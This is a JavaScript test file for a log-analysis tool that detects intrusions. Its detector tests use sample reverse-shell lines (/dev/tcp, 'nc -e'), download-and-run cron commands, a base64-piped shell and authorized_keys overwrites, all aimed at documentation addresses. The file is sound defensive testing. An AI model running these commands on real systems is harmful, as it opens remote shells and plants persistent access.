  assert.deepEqual(filterFindings(findings, verdicts, 'all', '<script>'), []);
  for (const term of ['dave', 'pc-7', '192.0.2.7']) assert.deepEqual(filterFindings(findings, verdicts, 'all', term).map(f => f.id), ['c']);
  assert.deepEqual(filterFindings(findings, verdicts, 'all', 'not-searched'), []);
  assert.deepEqual(filterFindings(findings, verdicts, 'all', ' alice  locked ').map(f => f.id), ['b']);
  assert.deepEqual(filterFindings(findings, verdicts, 'benign', 'locked ALICE').map(f => f.id), ['b']);
  assert.deepEqual(filterFindings(findings, verdicts, 'pending', 'locked alice'), []);
  assert.deepEqual(filterFindings(findings, verdicts, 'confirmed', 'pc-7 dave powershell').map(f => f.id), ['c']);
  assert.deepEqual(filterFindings(findings, verdicts, 'all', 'dave not-searched'), []);
  assert.deepEqual(filterFindings(findings, verdicts, 'all', 'alice powershell'), []);
  assert.equal(stepFinding(findings, verdicts, 'all', 'a', 1, 'alice locked').id, 'b');
  assert.equal(findingNavigation(findings, verdicts, 'all', 'b', 'alice locked').count, 1);

  assert.equal(stepFinding(findings, verdicts, 'all', 'a', 1, 'alice').id, 'b');
  assert.equal(stepFinding(findings, verdicts, 'all', 'b', 1, 'alice').id, 'd');
  assert.equal(stepFinding(findings, verdicts, 'all', 'd', 1, 'alice').id, 'b');
  assert.equal(stepFinding(findings, verdicts, 'pending', 'b', -1, 'alice').id, 'd');
  assert.equal(stepFinding(findings, verdicts, 'confirmed', 'b', 1, 'alice'), null);
  assert.equal(JSON.stringify(findings), original);
});

const pathOf = text => attackPath(analyze(text).storylines[0]).map(s => s.items.map(i => i.name));
const example = id => SCENARIOS.find(s => s.id === id).text;
test('the path lists places in the order they were used, and groups computers reached together', () => {
  assert.deepEqual(pathOf(example('lateral')), [['203.0.113.88'], ['svc_backup'], ['JUMP01'], ['10.0.2.15'], ['FS01', 'DB01', 'HR01', 'fs02'], ['Website']]);
  assert.deepEqual(pathOf(example('tickets')), [['198.51.100.23'], ['m.reyes'], ['REMOTE-01'], ['10.0.6.30'], ['DC-01'], ['svc-backup']]);
  assert.deepEqual(pathOf(example('breach')), [['203.0.113.42'], ['deploy'], ['web-01'], ['sysupdate']]);
  assert.equal(shortName('system:serviceaccount:ci:builder'), 'ci:builder');
});
test('every step on the path links to a finding whose lines name that place', () => {
  for (const s of SCENARIOS) {
    const r = analyze(s.text);
    for (const story of r.storylines) for (const stop of attackPath(story)) for (const item of stop.items) for (const d of item.did) {
      const f = r.findings.find(x => x.id === d.id); assert.ok(f, `${s.id}: ${d.text}`);
      if (stop.kind !== 'web') assert.ok(f.key === item.name || f.evidence.some(e => [e.src, e.user, e.host, ['ids', 'aws'].includes(e.parser) && e.fields.dst].some(v => v && v.toLowerCase() === item.name.toLowerCase())), `${s.id}: ${item.name}`);
    }
  }
});
test('the path says how long the login took, and how long the attack went on after it', () => {
  const at = (id, ...times) => ({ id, rule: { id }, evidence: times.map(([min, outcome, label = '', clock = 'abs']) => ({ outcome, ...(id === 'success-after-fail' && outcome === 'success' ? { type: 'Successful login' } : {}), time: { time: min * 60000, clock, label } })) });
  const pace = (...findings) => attackPace({ findings }).map(p => `${p.time} ${p.text}`);
  const guessed = at('success-after-fail', [2, 'failure'], [10, 'success']);
  assert.deepEqual(pace(at('port-sweep', [1, 'failure']), guessed, at('risky-sudo', [12, 'success'], [40, 'success'])), ['9 min from first try to login', '30 min from login to last activity seen']);
  assert.deepEqual(pace(guessed), ['8 min from first try to login']);
  assert.deepEqual(pace(guessed, at('risky-sudo', [10 + 72 * 60, 'success'])), ['8 min from first try to login', '3 days from login to last activity seen']);
  assert.deepEqual(pace(at('web-exploit', [1, 'success']), at('risky-sudo', [5, 'success'])), [], 'no login was seen');
  assert.deepEqual(pace(at('web-shell', [1, 'success']), guessed), [], 'they were already inside');
  assert.deepEqual(pace(guessed, at('risky-sudo', [12, 'success', 'Nov 30 (no year)', 'local'])), [], 'different clocks');
  assert.deepEqual(pace({ ...guessed, evidence: guessed.evidence.map(e => ({ ...e, time: { ...e.time, clock: 'local' } })) }, at('risky-sudo', [12, 'success', 'no year', 'local'])), [], 'dated and yearless times');
  assert.deepEqual(pace(guessed, { id: 'x', rule: { id: 'risky-sudo' }, evidence: [{ outcome: 'success', time: null }] }), [], 'an unknown time');
  assert.deepEqual(attackPace(analyze(example('breach')).storylines[0]).map(p => p.time), ['9 min', '7 min']);
  assert.deepEqual(attackPace(analyze(example('webshell')).storylines[0]), []);
  const many = at('risky-sudo', [12, 'success']); many.evidence = new Array(200000).fill(many.evidence[0]);
  assert.equal(pace(guessed, many).length, 2, 'a very large log');
});
test('the path leaves out failed attempts, and is not drawn when nothing got in or clocks differ', () => {
  assert.ok(!JSON.stringify(pathOf(example('breach'))).includes('oracle'), 'an account that was only guessed at');
  const story = analyze(example('breach')).storylines[0], only = id => ({ ...story, findings: story.findings.filter(f => id.includes(f.rule.id)) });
  assert.deepEqual(attackPath(only(['spray', 'port-sweep', 'brute-force'])), []);
  const mixed = structuredClone(only(['success-after-fail', 'risky-sudo']).findings.map(f => ({ ...f, rule: { id: f.rule.id, entity: f.rule.entity } })));
  assert.ok(attackPath({ ...story, findings: mixed }).length > 1);
  mixed.at(-1).evidence.forEach(e => { e.time.clock = 'local'; });
  assert.deepEqual(attackPath({ ...story, findings: mixed }), []);
});

test('finding navigation follows filters and never presents the same finding as a next step', () => {
  const finding = (id, title) => ({ id, title, key: title, evidence: [], rule: { attack: { id: 'T1000' } } });
  const findings = [finding('a', 'Alice'), finding('b', 'Bob'), finding('c', 'Alice'), finding('d', 'Alice')];
  const verdicts = { c: 'confirmed' };
  assert.deepEqual(findingNavigation(findings, verdicts, 'pending', 'a', 'alice'), { count: 2, position: 1, previous: 'd', next: 'd' });
  assert.deepEqual(findingNavigation(findings, verdicts, 'pending', 'd', 'alice'), { count: 2, position: 2, previous: 'a', next: 'a' });
  assert.deepEqual(findingNavigation(findings, verdicts, 'all', 'c', 'alice'), { count: 3, position: 2, previous: 'a', next: 'd' });
  assert.deepEqual(findingNavigation(findings, verdicts, 'pending', 'c', 'alice'), { count: 2, position: 0, previous: 'a', next: 'd' });
  assert.deepEqual(findingNavigation(findings, { a: 'benign', c: 'confirmed' }, 'pending', 'a', 'alice'), { count: 1, position: 0, previous: 'd', next: 'd' });
  assert.deepEqual(findingNavigation(findings, verdicts, 'all', 'b', 'bob'), { count: 1, position: 1, previous: null, next: null });
  assert.deepEqual(findingNavigation(findings, verdicts, 'confirmed', 'a', 'bob'), { count: 0, position: 0, previous: null, next: null });
});

const sudoLine = (cmd, { user = 'kim', at = '10:00:00' } = {}) => `2026-12-21T${at}+00:00 srv-1 sudo:   ${user} : TTY=pts/0 ; PWD=/home/${user} ; USER=root ; COMMAND=${cmd}`;
const keyLogin = (user, ip, at, method = 'publickey') => `2026-12-21T${at}+00:00 srv-1 sshd[7]: Accepted ${method} for ${user} from ${ip} port 50000 ssh2`;
test('ssh keys: writing to a key list fires for its owner; reading or copying it away does not', () => {
  const hits = c => analyze(sudoLine(c)).findings.filter(f => f.rule.id === 'ssh-key-added').map(f => f.key);
  for (const [c, owner] of [['/usr/bin/tee -a /root/.ssh/authorized_keys', 'root'], ['/bin/bash -c "echo ssh-ed25519 AAAA x >> /home/deploy/.ssh/authorized_keys"', 'deploy'], ['/bin/sh -c "cat k >> ~/.ssh/authorized_keys"', 'root'], ['/bin/sh -c "cat k >>~git/.ssh/authorized_keys"', 'git'],
    ['/usr/bin/cp /tmp/k /home/deploy/.ssh/authorized_keys', 'deploy'], ['/usr/bin/curl -so /var/lib/jenkins/.ssh/authorized_keys http://203.0.113.9/k', 'jenkins']]) assert.deepEqual(hits(c), [owner], c);
  for (const c of ['/usr/bin/cat /root/.ssh/authorized_keys', '/usr/bin/chmod 600 /root/.ssh/authorized_keys', '/usr/bin/cp /root/.ssh/authorized_keys /root/keys.bak', '/usr/bin/grep kim /root/.ssh/authorized_keys', '/usr/bin/ls /root/.ssh', '/bin/sh -c "cat /root/.ssh/authorized_keys > /tmp/x"', '/usr/bin/tee /etc/motd']) assert.deepEqual(hits(c), [], c);
  assert.deepEqual(analyze('2026-12-21T10:00:00+00:00 srv-1 sudo:   kim : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/tee -a /root/.ssh/authorized_keys').findings.filter(f => f.rule.id === 'ssh-key-added'), [], 'refused');
});
test('ssh keys: only a key login from a new address after the key was added counts as using it', () => {
  const add = sudoLine('/usr/bin/tee -a /home/deploy/.ssh/authorized_keys'), used = (...lines) => analyze(lines.join('\n')).findings.filter(f => f.rule.id === 'ssh-key-used');
  const [f] = used(add, keyLogin('deploy', '203.0.113.9', '11:00:00')); assert.equal(f.key, 'deploy'); assert.deepEqual(f.srcs, ['203.0.113.9']);
  assert.equal(used(keyLogin('deploy', '192.0.2.5', '09:00:00'), add, keyLogin('deploy', '192.0.2.5', '11:00:00')).length, 0, 'known address');
  assert.equal(used(keyLogin('deploy', '203.0.113.9', '09:00:00'), add).length, 0, 'login came first');
  assert.equal(used(add, keyLogin('deploy', '203.0.113.9', '11:00:00', 'password')).length, 0, 'password login');
  assert.equal(used(add, keyLogin('kim', '203.0.113.9', '11:00:00')).length, 0, 'another account');
  assert.equal(used(add, keyLogin('deploy', '203.0.113.9', '11:00:00').replace('srv-1', 'srv-2')).length, 0, 'another computer');
  assert.equal(used(add, keyLogin('deploy', '203.0.113.9', '11:00:00').replace('2026-12-21T11:00:00+00:00', 'Dec 21 11:00:00')).length, 0, 'clocks that cannot be compared');
});
test('planted key case: coming back from another address stays one story', () => {
  const c = caseOf('key'), [s] = c.storylines;
  assert.equal(c.unparsed.length, 0); assert.equal(c.storylines.length, 1); assert.deepEqual([s.src, ...s.also], ['203.0.113.61', '198.51.100.140']);
  assert.match(s.findings.find(f => f.id === 'risky-sudo:root').linkedVia, /root login from 198\.51\.100\.140/);
  assert.ok(!c.findings.some(f => f.key === 'priya' || f.key === '192.0.2.40'), 'normal work is harmless');
  assert.ok(shortAnswer(c).next.some(t => /SSH key/.test(t.text ?? t)));
  const remove = responsePlan(s).find(p => /Remove the SSH key added to root/.test(p.text)); assert.equal(remove.commands[0].text, 'sudo cat ~root/.ssh/authorized_keys');
  assert.ok(!responsePlan(s).some(p => /Reset the password and sessions for root/.test(p.text)));
  assert.match(narrate(s).map(p => p.text).join(' '), /because the key added to root was used from there/);
  const stop = attackPath(s).at(-1).items[0]; assert.equal(stop.name, '198.51.100.140'); assert.equal(stop.did[0].text, 'Used the new key');
  // Someone else guessing at that account is not the same attacker.
  const other = [sudoLine('/usr/bin/tee -a /root/.ssh/authorized_keys'), ...[1, 2, 3, 4].map(i => `2026-12-21T12:00:0${i}+00:00 srv-1 sshd[9]: Failed password for root from 203.0.113.200 port 1 ssh2`)];
  assert.ok(analyze(other.join('\n')).storylines.every(x => !x.also.length));
});

const cronLine = (cmd, { user = 'web', at = '10:00:01', host = 'srv-1' } = {}) => `2026-12-21T${at}+00:00 ${host} CRON[7]: (${user}) CMD (${cmd})`;
test('timed jobs: downloaded, disguised, hidden and temporary scripts fire; everyday jobs do not', () => {
  const hit = c => analyze(cronLine(c)).findings.find(f => f.rule.id === 'cron-job');
  for (const [c, why] of [['curl -s http://203.0.113.9/u.sh | sh', /downloads a script/], ['wget -qO- http://203.0.113.9/x|/bin/bash >/dev/null 2>&1', /downloads a script/], ['bash -c "$(curl -fsSL http://203.0.113.9/x)"', /downloads a script/], ['(curl -s http://203.0.113.9/x || wget -q -O - http://203.0.113.9/x) | bash', /downloads a script/],
    ['echo Y3VybA== | base64 -d | sh', /disguised/], ['/tmp/.x/upd', /temporary/], ['cd / && /dev/shm/kw -c 1', /temporary/], ['/home/web/.sysupd >/dev/null 2>&1', /hidden/], ['sh /usr/local/bin/.sync', /hidden/], ['bash -i >& /dev/tcp/203.0.113.9/443 0>&1', /remote shell/], ['nc -e /bin/sh 203.0.113.9 443', /remote shell/]]) assert.match(hit(c)?.summary || '', why, c);
  for (const c of ['cd / && run-parts --report /etc/cron.hourly', 'curl -fsS https://status.example.com/ping']) assert.deepEqual(ids(analyze(cronLine(c, { user: 'root' }))), [], `${c} is not flagged at all`);
  for (const c of ['cd / && run-parts --report /etc/cron.hourly', '"/root/.acme.sh"/acme.sh --cron --home "/root/.acme.sh"', '/home/web/.local/bin/report', 'curl -fsS https://status.example.com/ping', 'curl -s https://api.example.com/x | jq .id > /tmp/out.json', 'find /tmp -mtime +7 -delete', '/usr/bin/backup --out /tmp/backup.tgz', '. /home/web/.profile; /home/web/run.sh', '[ -x /etc/init.d/x ] && /usr/lib/x/clean', 'rsync -a /srv/ /backup/ | sh-log', 'nice -n 10 /opt/app/job', 'nc -zv 10.0.0.5 5432']) assert.equal(hit(c), undefined, c);
  assert.equal(hit('nc -e /bin/sh 203.0.113.9 443').severity, 4);
  assert.ok(!ids(analyze(cronLine('/tmp/.x/upd'))).includes('risky-sudo'), 'one job, one finding');
});
test('timed jobs: counts runs, says how often, and includes who changed the list before them', () => {
  const edit = (user, at) => `2026-12-21T${at}+00:00 srv-1 crontab[5]: (${user}) REPLACE (${user})`, runs = ['10:00:01', '10:05:01', '10:10:02'].map(at => cronLine('/tmp/x', { at }));
  const f = analyze([edit('web', '09:58:00'), edit('kim', '09:59:00'), ...runs, edit('web', '11:00:00')].join('\n')).findings.find(x => x.rule.id === 'cron-job');
  assert.deepEqual(f.evidence.map(e => e.n), [1, 3, 4, 5]); assert.match(f.summary, /It ran 3 times, every 5 min\./);
  const two = analyze([runs[0], runs[1]].join('\n')).findings.find(x => x.rule.id === 'cron-job'); assert.match(two.summary, /It ran 2 times\.$/, 'two runs are not a pattern');
  const listed = analyze('2026-12-21T10:00:00+00:00 srv-1 crontab[5]: (root) LIST (web)'); assert.equal(listed.unparsed.length + listed.findings.length, 0);
});
test('timed job case: the job is part of the break-in, with a step to remove it', () => {
  const c = caseOf('cron'), [s] = c.storylines, a = shortAnswer(c);
  assert.equal(c.unparsed.length, 0); assert.equal(a.level, 'high'); assert.equal(s.src, '203.0.113.118');
  assert.deepEqual(s.findings.map(f => f.rule.id).filter(id => id === 'cron-job'), ['cron-job']);
  assert.ok(!c.findings.some(f => ['omar', 'root', 'backup'].includes(f.key)), 'normal jobs and the admin are harmless');
  assert.match(narrate(s).map(p => p.text).join(' '), /was set up for webshop, every 15 min/);
  assert.equal(responsePlan(s).find(p => /timed job/.test(p.text)).commands[0].text, 'sudo crontab -l -u webshop');
  assert.ok(attackPath(s).some(x => x.items.some(i => i.did.some(d => d.text === 'Timed job added'))));
});

test('copy inspected lines sends exact text to clipboard only and handles blocked access', async () => {
  const raw = '  2026-12-23 <tag>&"\' log ⛔  ';
  const received = [];
  assert.equal(await copyRawLine(raw, { writeText: async text => received.push(text) }), true);
  assert.deepEqual(received, [raw]);
  assert.equal(await copyRawLine(raw, undefined), false);
  assert.equal(await copyRawLine(raw, { writeText: async () => { throw new Error('denied'); } }), false);
  assert.equal(await copyRawLine(raw, { writeText: () => { throw new Error('denied'); } }), false);
  assert.equal(await copyRawLine(null, { writeText: async text => received.push(text) }), false);
  assert.deepEqual(received, [raw]);
});

test('unread export includes all filtered physical lines, not only the current page', () => {
  const lines = Array.from({ length: 1001 }, (_, i) => ({
    n: i + 2,
    raw: i % 2 === 0 ? `  marker <tag> & "quote" ${i}  ` : 'exclude'
  }));
  const matches = filterBlindSpots(lines, 'marker');
  assert.equal(matches.length, 501);
  const text = numberedLogText(matches);
  assert.equal(text.split('\n').length, matches.length + 1);
  assert.equal(text.split('\n')[0], 'L2\t  marker <tag> & "quote" 0  ');
  assert.equal(text.split('\n').at(-2), 'L1002\t  marker <tag> & "quote" 1000  ');
  assert.equal(text.includes('exclude'), false);
  assert.equal(numberedLogText(filterBlindSpots(lines, 'line:502')), 'L502\t  marker <tag> & "quote" 500  \n');
  assert.equal(numberedLogText(filterBlindSpots(lines, 'nonexistent')), '');
});

test('event markers prioritize remaining findings and keep harmless evidence accessible', () => {
  const lines = [{ n: 1, raw: 'first' }, { n: 2, raw: 'second' }, { n: 3, raw: 'third' }, { n: 4, raw: 'unused' }];
  const findings = [
    { id: 'high', severity: 4, evidence: [lines[0], lines[1]] },
    { id: 'low', severity: 2, evidence: [lines[0], lines[2]] },
    { id: 'middle', severity: 3, evidence: [lines[0]] },
    { id: 'tie', severity: 3, evidence: [lines[0]] }
  ];
  const markers = verdicts => [...eventFindingMarkers(findings, verdicts)]
    .map(([line, { finding, harmless }]) => [line, finding.id, harmless]);
  assert.deepEqual(markers({}), [[1, 'high', false], [2, 'high', false], [3, 'low', false]]);
  assert.deepEqual(markers({ high: 'benign' }), [[1, 'middle', false], [2, 'high', true], [3, 'low', false]]);
  assert.deepEqual(markers({ high: 'benign', middle: 'benign', tie: 'confirmed' }), [[1, 'tie', false], [2, 'high', true], [3, 'low', false]]);
  const allBenign = Object.fromEntries(findings.map(f => [f.id, 'benign']));
  assert.deepEqual(markers(allBenign), [[1, 'high', true], [2, 'high', true], [3, 'low', true]]);
  assert.deepEqual(filterEvidenceEvents(lines, allFindingEvidence(findings)).map(e => e.n), [1, 2, 3]);
  assert.deepEqual(markers({ ...allBenign, low: '' }), [[1, 'low', false], [2, 'high', true], [3, 'low', false]]);
  assert.equal(eventFindingMarkers([], {}).size, 0);
});

test('only case files and text reports complete the case-export step', () => {
  const html = readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  const formats = [...html.matchAll(/name="fmt" value="([^"]+)"/g)].map(m => m[1]);
  assert.deepEqual(formats.filter(isCaseExport).sort(), ['json', 'md']);
  assert.ok(formats.includes('raw-matches'));
  assert.equal(isCaseExport(null), false);
  assert.equal(isCaseExport('unknown'), false);
});

test('every export format on the page has a handler, and one is picked by default', () => {
  const html = readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  const app = readFileSync(new URL('../js/app.js', import.meta.url), 'utf8');
  const formats = [...html.matchAll(/name="fmt" value="(\w+)"( checked)?/g)];
  assert.deepEqual(formats.map(m => m[1]).sort(), ['csv', 'ioc', 'json', 'matches', 'md', 'nav', 'png', 'print']);
  assert.equal(formats.filter(m => m[2]).length, 1);
  for (const [, f] of formats) if (f !== 'ioc') assert.ok(app.includes(`fmt === '${f}'`), f);
});

test('links to the README land on a real heading', () => {
  const html = readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  const readme = readFileSync(new URL('../README.md', import.meta.url), 'utf8');
  const slugs = [...readme.matchAll(/^#+ (.+)$/gm)].map(m => m[1].toLowerCase().replace(/[^\w\s-]/g, '').replace(/\s/g, '-'));
  const links = [...html.matchAll(/signal-log-investigator#([\w-]+)"/g)].map(m => m[1]);
  assert.ok(links.length); for (const l of links) assert.ok(slugs.includes(l), l);
});


test('entity search finds accounts, sources and hosts before a display cap', () => {
  const entries = [
    ...Array.from({ length: 250 }, (_, n) => ({ kind: 'user', key: 'account-' + n, risk: 250 - n })),
    { kind: 'src', key: '192.0.2.42', risk: 0 },
    { kind: 'host', key: 'LAB-042', risk: 0 },
    { kind: 'user', key: 'Lab-042 "<tag>"', risk: 0 }
  ];
  assert.equal(filterEntities(entries, '  ACCOUNT-249  ')[0], entries[249]);
  assert.deepEqual(filterEntities(entries, 'lab-042'), entries.slice(-2));
  assert.deepEqual(filterEntities(entries, '192.0.2.42'), [entries[250]]);
  assert.deepEqual(filterEntities(entries, '"<tag>"'), [entries.at(-1)]);
  assert.deepEqual(filterEntities(entries, 'not there'), []);
  assert.equal(filterEntities(entries, ' '), entries);
});

test('risk-only entity search includes positive scores and preserves exact matching evidence', () => {
  const entries = [
    {kind: 'src', key: '192.0.2.10', risk: 6, events: [{n: 1}]},
    {kind: 'src', key: '192.0.2.11', risk: 0, events: [{n: 2}]},
    {kind: 'host', key: 'Lab-01', risk: 2, events: [{n: 3}]},
    {kind: 'host', key: 'Lab-02', risk: 0, events: [{n: 4}]},
  ];
  assert.deepEqual(filterEntities(entries, '', true), [entries[0], entries[2]]);
  assert.deepEqual(filterEntities(entries, ' lab ', true), [entries[2]]);
  assert.deepEqual(filterEntities(entries, '192.0.2.11', true), []);
  assert.deepEqual(filterEntities(entries, '192.0.2.11', false), [entries[1]]);
  assert.equal(filterEntities(entries, 'lab', true)[0], entries[2]);
  assert.deepEqual(pageEntities(filterEntities(entries, '', true), 'src', 99).rows, [entries[0]]);
});

test('clearing ranked entity filters restores all groups and keeps other investigation state intact', () => {
  const entries = [{ kind: 'user', key: 'analyst', risk: 4 }, { kind: 'host', key: 'lab', risk: 0 }];
  const state = { entitySearch: 'lab', entityRiskOnly: true, entityPages: { user: 2, host: 1 }, indicatorPages: { addresses: 3 }, eventPage: 5, verdicts: { check: 'benign' }, notes: { check: 'Reviewed' } };
  assert.equal(entityFiltersActive(state.entitySearch, state.entityRiskOnly), true);
  assert.deepEqual(filterEntities(entries, state.entitySearch, state.entityRiskOnly), []);
  Object.assign(state, emptyEntityFilters());
  assert.equal(entityFiltersActive(state.entitySearch, state.entityRiskOnly), false);
  assert.equal(filterEntities(entries, state.entitySearch, state.entityRiskOnly), entries);
  assert.deepEqual(state, { entitySearch: '', entityRiskOnly: false, entityPages: {}, indicatorPages: { addresses: 3 }, eventPage: 5, verdicts: { check: 'benign' }, notes: { check: 'Reviewed' } });
  assert.ok(entityFiltersActive('', true)); assert.ok(entityFiltersActive('lab', false));
  assert.equal(entityFiltersActive(' ', false), false);
  assert.notEqual(emptyEntityFilters().entityPages, emptyEntityFilters().entityPages);
});

test('entity pages reach every ranked result independently after filtering', () => {
  const build = (kind, n) => Array.from({ length: n }, (_, i) => ({ kind, key: kind + '-' + i, risk: n - i }));
  const users = build('user', 405), sources = build('src', 201), hosts = build('host', 5);
  const entities = [...users, ...sources, ...hosts];
  const first = pageEntities(entities, 'user', 0), second = pageEntities(entities, 'user', 1), last = pageEntities(entities, 'user', 2);
  assert.equal(first.total, 405);
  assert.equal(first.count, 3);
  assert.deepEqual([...first.rows, ...second.rows, ...last.rows], users);
  assert.equal(last.start, 400); assert.equal(last.end, 405);
  assert.equal(pageEntities(entities, 'user', 100).index, 2);
  assert.equal(pageEntities(entities, 'user', -1).index, 0);
  assert.equal(pageEntities(entities, 'src', 1).rows[0], sources[200]);
  assert.deepEqual(pageEntities(entities, 'host', 8).rows, hosts);
  assert.deepEqual(pageEntities(filterEntities(entities, 'user-404'), 'user', 2).rows, [users[404]]);
  assert.deepEqual(pageEntities(filterEntities(entities, 'missing'), 'user', 2).rows, []);
});

test('line jump resolves physical lines including unread, not blank line or row index', () => {
  const lines = [{ n: 1 }, { n: 3 }, { n: 501 }];
  assert.equal(resolveLogLine(lines, ' 003 '), 3);
  assert.equal(resolveLogLine(lines, '501'), 501);
  for (const invalid of ['', '2', '0', '-1', '1.5', '1e0', 'Infinity', '9007199254740993', '501foo']) {
    assert.equal(resolveLogLine(lines, invalid), null, invalid);
  }
});

test('Windows services: odd ones are flagged, installed programs are not', () => {
  const at = '2026-12-21T12:00:00+00:00 PC-1 EventID=';
  const service = (path, name = 'Helper') => analyze(`${at}7045 ServiceName=${name} ImagePath="${path}" AccountName=LocalSystem`);
  const hit = r => r.findings.some(f => f.rule.id === 'win-service');
  for (const p of ['C:\\Users\\Public\\a.exe', '%COMSPEC% /c echo x', 'C:\\Windows\\System32\\cmd.exe /c start a', 'powershell -File C:\\x.ps1', '\\\\127.0.0.1\\ADMIN$\\a.exe', 'C:\\ProgramData\\a.exe', '%TEMP%\\a.exe', '%SystemRoot%\\PSEXESVC.exe'])
    assert.ok(hit(service(p)), p);
  for (const p of ['C:\\Program Files\\Users\\a.exe', "'C:\\Program Files (x86)\\App\\a.exe' --service", 'C:\\Windows\\System32\\svchost.exe -k netsvcs', 'C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe', '\\SystemRoot\\System32\\drivers\\a.sys', '%SystemRoot%\\System32\\spoolsv.exe', ''])
    assert.ok(!hit(service(p)), p);
  const r = service('C:\\Users\\Public\\a.exe'); assert.equal(r.events[0].user, undefined, 'the service account did not install it'); assert.equal(r.findings[0].key, 'PC-1');
  assert.equal(analyze(`${at}4697 SubjectUserName=PC-1$ ServiceName=a ServiceFileName="C:\\Temp\\a.exe"`).findings[0].key, 'PC-1');
  for (const c of ['sc create x binPath= C:\\Users\\Public\\a.exe start= auto', 'sc.exe \\\\FS01 create x binpath= C:\\Temp\\a.exe', 'powershell New-Service -Name x -BinaryPathName C:\\Temp\\a.exe']) assert.ok(hit(analyze(proc(c))), c);
  for (const c of ['sc query x', 'sc create x binPath= C:\\Apps\\a.exe', 'sc delete x']) assert.ok(!hit(analyze(proc(c))), c);
  const xml = prepare(winEvent(7045, 5, { ServiceName: 'x', ImagePath: '"C:\\Users\\Public\\a.exe" -s', StartType: 'auto start', AccountName: 'LocalSystem' }));
  assert.ok(hit(analyze(xml.text)));
});
test('startup programs: adding one is flagged, reading or removing one is not', () => {
  const hit = c => analyze(proc(c)).findings.some(f => f.rule.id === 'startup-entry'), run = 'Software\\Microsoft\\Windows\\CurrentVersion\\Run';
  for (const c of [`reg add HKCU\\${run} /v a /d b.exe`, `reg.exe add 'HKLM\\${run}Once' /v a /d b.exe`, `powershell Set-ItemProperty -Path HKCU:\\${run} -Name a -Value b.exe`, 'cmd /c copy a.lnk C:\\Users\\p\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup']) assert.ok(hit(c), c);
  for (const c of [`reg query HKCU\\${run}`, `reg delete HKCU\\${run} /v a`, 'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU /v a', `reg add HKCU\\${run}MRU /v a`]) assert.ok(!hit(c), c);
});
test('restart case: one break-in, both ways back in are named, and the printer service is left alone', () => {
  const c = caseOf('restart'), s = c.storylines[0], plan = responsePlan(s);
  assert.equal(c.storylines.length, 1); assert.equal(shortAnswer(c).level, 'high');
  assert.ok(!c.findings.some(f => f.key === 'it.admin'));
  assert.deepEqual(pathOf(example('restart')), [['198.51.100.61'], ['scanner'], ['DESK-04']]);
  assert.match(narrate(s).map(p => p.text).join('\n'), /service named WinUpdateHelper on DESK-04[^]*start at sign-in, named PhotoSync/);
  assert.ok(plan.some(p => p.commands.some(x => x.text === 'Stop-Service -Name WinUpdateHelper\nsc.exe delete WinUpdateHelper')));
  assert.ok(plan.some(p => /Remove PhotoSync from the startup list/.test(p.text)));
  assert.deepEqual(commandsFor('service', 'a;reboot', [{ parser: 'windows', fields: {} }]), []);
});
const aws = (eventName, requestParameters, more = {}) => JSON.stringify({ eventTime: '2026-12-21T10:00:00Z', eventSource: 's3.amazonaws.com', eventName, sourceIPAddress: '192.0.2.31', userIdentity: { type: 'IAMUser', userName: 'ivy.t', arn: 'arn:aws:iam::1:user/ivy.t' }, requestParameters, ...more });
const bucketPolicy = (Principal, more) => ({ bucketName: 'files', bucketPolicy: { Statement: [{ Effect: 'Allow', Principal, Action: 's3:GetObject', ...more }] } });
test('cloud files: opening them to everyone is flagged, narrower sharing is not', () => {
  const hit = (...a) => ids(analyze(aws(...a))).includes('storage-public');
  const uri = who => ({ bucketName: 'files', AccessControlPolicy: { AccessControlList: { Grant: [{ Grantee: { URI: `http://acs.amazonaws.com/groups/${who}` } }] } } });
  for (const a of [['PutBucketPolicy', bucketPolicy('*')], ['PutBucketPolicy', bucketPolicy({ AWS: ['*'] })], ['PutBucketPolicy', { bucketName: 'files', bucketPolicy: JSON.stringify(bucketPolicy('*').bucketPolicy) }],
    ['PutBucketAcl', { bucketName: 'files', 'x-amz-acl': ['public-read'] }], ['PutBucketAcl', uri('global/AllUsers')],
    ['ModifySnapshotAttribute', { snapshotId: 'snap-0a', createVolumePermission: { add: { items: [{ group: 'all' }] } } }], ['ModifyDBSnapshotAttribute', { dBSnapshotIdentifier: 'nightly', valuesToAdd: ['all'] }]]) assert.ok(hit(...a), JSON.stringify(a));
  for (const a of [['PutBucketPolicy', bucketPolicy({ AWS: 'arn:aws:iam::1:user/a' })], ['PutBucketPolicy', bucketPolicy({ Service: 'cloudfront.amazonaws.com' })], ['PutBucketPolicy', bucketPolicy('*', { Effect: 'Deny' })],
    ['PutBucketPolicy', bucketPolicy('*', { Condition: { IpAddress: { 'aws:SourceIp': '192.0.2.0/24' } } })], ['PutBucketPolicy', bucketPolicy('*'), { errorCode: 'AccessDenied' }], ['PutBucketPolicy', { bucketName: 'files', bucketPolicy: '{' }],
    ['PutBucketPolicy', undefined], ['PutBucketAcl', { bucketName: 'files', 'x-amz-acl': ['private'] }], ['PutBucketAcl', uri('s3/LogDelivery')], ['DeleteBucketPublicAccessBlock', { bucketName: 'files' }],
    ['ModifySnapshotAttribute', { snapshotId: 'snap-0a', createVolumePermission: { remove: { items: [{ group: 'all' }] } } }], ['ModifySnapshotAttribute', { snapshotId: 'snap-0a', createVolumePermission: { add: { items: [{ userId: '1' }] } } }]]) assert.ok(!hit(...a), JSON.stringify(a));
});
test('cloud firewall: ports opened to any address are flagged, websites and known addresses are not', () => {
  const open = (fromPort, toPort, range = { ipRanges: { items: [{ cidrIp: '0.0.0.0/0' }] } }, ipProtocol = 'tcp') => analyze(aws('AuthorizeSecurityGroupIngress', { groupId: 'sg-0a1', ipPermissions: { items: [{ ipProtocol, fromPort, toPort, ...range }] } }, { eventSource: 'ec2.amazonaws.com' })).findings.find(f => f.rule.id === 'cloud-firewall');
  assert.equal(open(22, 22).severity, 3); assert.equal(open(8080, 8080).severity, 2); assert.match(open(3380, 3390).title, /ports 3380-3390/);
  assert.match(open(undefined, undefined, undefined, '-1').title, /every port/);
  assert.ok(open(3389, 3389, { ipv6Ranges: { items: [{ cidrIpv6: '::/0' }] } }));
